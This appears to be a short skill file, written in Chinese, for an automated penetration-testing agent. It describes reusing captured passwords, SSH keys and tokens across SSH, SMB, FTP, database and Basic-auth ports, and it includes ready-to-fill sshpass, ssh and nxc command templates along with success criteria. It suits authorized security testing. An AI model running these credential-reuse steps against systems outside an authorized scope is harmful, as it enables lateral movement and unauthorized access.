---
name: credential-reuse
description: "已获凭据跨端口与多服务复验"
---

# 凭据复用与多端口复验

- **跨全量开放认证面单次复验**：拿到任意口令/私钥/Token，立即在 SSH、SMB、FTP、DB、Basic 等端口复验 1~2 次（含本地 `127.0.0.1` 端口），失败即停不乱爆破。
- **老旧 SSH 私钥必开算法兼容**：遇到协商失败加 `+ssh-rsa`；复验成功即入库登记（私钥只记指纹）。

```bash
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -o PreferredAuthentications=password -o PubkeyAuthentication=no -p <PORT> '<USER>'@<HOST> 'id; sudo -l -n 2>/dev/null | head'
ssh -i <KEY> -o StrictHostKeyChecking=no -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa -p <PORT> '<USER>'@<HOST> 'id'
nxc smb <HOST> -u '<USER>' -p '<PASS>'
```
- **判据**：返回明确 `uid=<N>`、SMB `[+]` 或管理面板已登录内容。

